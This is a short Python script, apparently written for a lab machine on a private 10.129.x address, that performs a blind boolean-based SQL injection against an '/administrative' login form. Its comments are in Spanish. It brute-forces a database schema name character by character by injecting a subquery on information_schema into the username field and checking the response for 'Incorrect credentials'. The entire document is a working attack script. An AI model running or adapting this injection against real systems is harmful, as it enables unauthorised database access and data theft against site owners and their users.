#!/usr/bin/python3

from pwn import *
import requests, pdb, string, signal, sys, time

def def_handler(sig, frame):
    print("\n\n[!] Saliendo...\n")
    sys.exit(1)

#Ctrl C
signal.signal(signal.SIGINT, def_handler)

#Variables globales
login_url = "http://10.129.15.159/administrative"
characters = string.ascii_lowercase + "-_"

def makeRequest():

    p1 = log.progress("Fuerza bruta")
    p1.status("Iniciando proceso de fuerza bruta")
    
    time.sleep(2)

    database = ""

    p2 = log.progress("Database")

    for position in range(1, 100):
        for character in characters:
            post_data = {
                'uname' : "test' or (select substring(schema_name, %d, 1)  from information_schema.schemata limit 1, 1)='%s'#" % (position, character),
                'password' : "test"

            }

            p1.status(post_data['uname'])

            r = requests.post(login_url, data=post_data)

            if "Incorrect credentials" not in r.text:

                database += character
                p2.status(database)
                break

if __name__ == '__main__':

    makeRequest()

